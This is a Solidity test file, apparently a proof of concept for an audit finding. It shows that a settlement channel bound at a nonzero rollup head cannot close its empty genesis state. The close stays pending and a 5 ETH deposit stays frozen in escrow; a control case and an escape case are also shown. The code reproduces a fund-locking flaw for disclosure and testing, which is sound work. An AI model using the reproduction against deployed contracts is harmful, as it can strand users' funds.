// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// PoC for `empty-genesis-head-unclosable-bind-floor`.
// Attacks the unmodified ChannelSettlementManager, CloseFundingMaterializer, and
// ChannelSettlementVerifier binder. Only the external MLE proof adapters
// (MockPinnedMleVerifierV2: compact proof == abi.encode(uint256[] publicInputs))
// and the Rollup ledger (MockRollupRegistry double with a settable canonical head)
// are stand-ins.

import {CloseSettlementBase, MockRollupRegistry} from "./CloseSettlementBase.sol";
import {ChannelSettlementManager, IChannelSettlementVerifier} from "../src/ChannelSettlementManager.sol";
import {CloseFundingMaterializer} from "../src/CloseFundingMaterializer.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {MockPinnedMleVerifierV2} from "./helpers/MockPinnedMleVerifierV2.sol";

contract EmptyGenesisBindFloorRollup is MockRollupRegistry {
    address public immutable deployer = msg.sender;
    uint64 public blockNumber;
    uint64 public latestFinalizedBlockNumber;
    CloseFundingMaterializer public materializer;
    mapping(uint32 => uint256) public escrow;

    constructor(IChannelSettlementVerifier v) MockRollupRegistry(v) {}

    function setHead(uint64 n) external {
        blockNumber = n;
        latestFinalizedBlockNumber = n;
    }

    function bind(CloseFundingMaterializer m, address manager) external {
        materializer = m;
        m.bindManager(manager);
    }

    function setEscrow(uint32 token, uint256 amount) external {
        escrow[token] = amount;
    }

    function creditChannelExit(address recipient, uint32 token, uint256 amount) external {
        require(msg.sender == address(materializer), "only materializer");
        require(escrow[token] >= amount, "insufficient escrow");
        escrow[token] -= amount;
        pendingWithdrawals[recipient] += amount;
    }
}

contract EmptyGenesisHeadUnclosableBindFloorTest is CloseSettlementBase {
    bytes32 constant EXT = keccak256("finalized extended state");
    bytes32 constant GENESIS_COMMITMENT = keccak256("initial Balance commitment");

    EmptyGenesisBindFloorRollup rollup;
    CloseFundingMaterializer materializer;
    address alice2 = makeAddr("stranded depositor");

    function _deploy(uint64 headAtBind) internal {
        rollup = new EmptyGenesisBindFloorRollup(IChannelSettlementVerifier(address(verifier)));
        registry = rollup;
        bytes32[] memory members = new bytes32[](3);
        members[0] = USER_A;
        members[1] = USER_B;
        members[2] = USER_C;
        registry.register(uint32(CHANNEL_ID), BP_MEMBER_SLOT, members);
        MockPinnedMleVerifierV2 b = new MockPinnedMleVerifierV2(block.chainid);
        materializer = new CloseFundingMaterializer(IntmaxRollup(payable(address(rollup))), b, b, b);
        manager = _deployManagerWithMaterializer(registry, alice, bob, carol, address(materializer));
        // Other channels on the shared rollup have already advanced the canonical finalized head.
        rollup.setHead(headAtBind);
        rollup.bind(materializer, address(manager));
        assertEq(materializer.lastPostedBlock(uint32(CHANNEL_ID)), headAtBind);
        vm.deal(address(rollup), 100 ether);
        rollup.setEscrow(0, 5 ether); // Alice's 5 ETH L1 deposit, escrowed, never imported
    }

    function _word(uint256[] memory pi, uint256 offset, bytes32 value) internal pure {
        for (uint256 i; i < 8; ++i) {
            pi[offset + i] = uint32(uint256(value) >> (224 - 32 * i));
        }
    }

    /// Empty genesis close intent: zero fund vector, registry [ETH], settled chain 0.
    function _genesisIntent() internal pure returns (ChannelSettlementManager.CloseIntent memory i) {
        i = _intentWithFund(1, 0, 0, 1, 0);
        i.finalSettledTxChain = bytes32(0);
    }

    /// CloseAssetBacking over the bare initial Balance proof: chain 0, block_r 0, anchor 0.
    function _backing(ChannelSettlementManager.CloseIntent memory i, uint64 anchor, uint64 processedSend)
        internal
        view
        returns (bytes memory)
    {
        uint256[] memory pi = new uint256[](35);
        pi[0] = uint32(CHANNEL_ID);
        _word(pi, 1, i.finalSettledTxChain);
        _word(pi, 9, verifier.tokenFundsDigest(i.tokenRegistry, i.tokenCount, i.channelFundAmounts));
        _word(pi, 17, EXT);
        pi[25] = anchor;
        pi[26] = processedSend;
        _word(pi, 27, GENESIS_COMMITMENT);
        return abi.encode(pi);
    }

    function _lateDeposit(bytes32 previous, uint64 anchor) internal view returns (bytes memory) {
        uint256[] memory pi = new uint256[](49);
        pi[0] = uint32(CHANNEL_ID);
        _word(pi, 1, previous);
        _word(pi, 9, keccak256("next"));
        _word(pi, 17, EXT);
        pi[25] = anchor;
        _word(pi, 26, keccak256("deposit nullifier"));
        for (uint256 k; k < 5; ++k) {
            pi[34 + k] = uint32(uint160(alice2) >> (128 - 32 * k));
        }
        pi[39] = 0;
        pi[46] = uint64(5 ether) >> 32;
        pi[47] = uint32(uint64(5 ether));
        pi[48] = 1;
        return abi.encode(pi);
    }

    /// Control: first channel on the rollup (bound at head 0). The genesis head closes and the
    /// unimported deposit is refunded through G23 claimLateDeposit.
    function test_control_boundAtZero_genesisClosesAndDepositRefunded() external {
        _deploy(0);
        ChannelSettlementManager.CloseIntent memory g = _genesisIntent();
        bytes memory backing = _backing(g, 0, 0);
        materializer.attestSignedHeadBacking(manager, backing);
        _requestCloseAndElapseGrace();
        manager.submitCloseIntent(g, _closeProof(g));
        vm.warp(block.timestamp + CHALLENGE_PERIOD + 1);
        manager.finalizeCloseGuarded(manager.getPendingClose().closeIntentDigest, manager.closeRequestGeneration());
        materializer.materializeSignedHead(manager, backing);
        rollup.setHead(4);
        materializer.claimLateDeposit(manager, _lateDeposit(GENESIS_COMMITMENT, 4));
        assertEq(rollup.pendingWithdrawals(alice2), 5 ether);
    }

    /// Bug: identical genesis head, manager bound at finalized head 3 (second channel).
    function test_bug_boundAtThree_closePendingForeverDepositFrozen() external {
        _deploy(3);
        ChannelSettlementManager.CloseIntent memory g = _genesisIntent();
        materializer.attestSignedHeadBacking(manager, _backing(g, 0, 0)); // receipt accepted
        _requestCloseAndElapseGrace();
        assertEq(uint8(manager.channelStatus()), uint8(ChannelSettlementManager.ChannelLifecycleStatus.ClosePending));

        bytes memory proof = _closeProof(g);
        vm.expectRevert(CloseFundingMaterializer.BackingProofNotAttested.selector);
        manager.submitCloseIntent(g, proof);

        // No pending close -> no cancel, no finalize, no second request.
        ChannelSettlementManager.CancelCloseRequest memory req;
        vm.expectRevert(ChannelSettlementManager.CloseNotActive.selector);
        manager.cancelClose(req, "");
        uint64 gen = manager.closeRequestGeneration();
        vm.expectRevert(ChannelSettlementManager.CloseNotActive.selector);
        manager.finalizeCloseGuarded(bytes32(0), gen);
        uint64 n = manager.currentCloseFreezeNonce();
        uint64 f = manager.highestCancelledRevivedStateVersion();
        vm.prank(alice);
        vm.expectRevert(ChannelSettlementManager.ChannelAlreadyFrozen.selector);
        manager.requestClose(n, f);

        // A year later nothing has changed; the refund lane is unreachable.
        vm.warp(block.timestamp + 365 days);
        rollup.setHead(400);
        vm.expectRevert(CloseFundingMaterializer.BackingProofNotAttested.selector);
        manager.submitCloseIntent(g, proof);
        vm.expectRevert(CloseFundingMaterializer.ChannelExitManagerNotClosed.selector);
        materializer.claimLateDeposit(manager, _lateDeposit(bytes32(0), 4));
        assertEq(rollup.escrow(0), 5 ether, "deposit stuck in escrow");
        assertEq(uint8(manager.channelStatus()), uint8(ChannelSettlementManager.ChannelLifecycleStatus.ClosePending));
    }

    /// The only escape: a NEW N-of-N signed head with a post-binding Balance transition (e.g. the
    /// import of the deposit, block_r >= 3). Admissible even after the freeze, but it needs the very
    /// co-signer whose stall/refusal caused the close.
    function test_escape_requiresNewNofNSignedImportHead() external {
        _deploy(3);
        _requestCloseAndElapseGrace();
        ChannelSettlementManager.CloseIntent memory imp = _intentWithFund(1, 0, 0, 1, 5 ether);
        imp.finalSettledTxChain = keccak256("chain after deposit import");
        rollup.setHead(4); // the deposit's block finalized; nothing posted for this channel
        materializer.attestSignedHeadBacking(manager, _backing(imp, 4, 4));
        manager.submitCloseIntent(imp, _closeProof(imp));
        assertTrue(manager.getPendingClose().active);
    }
}
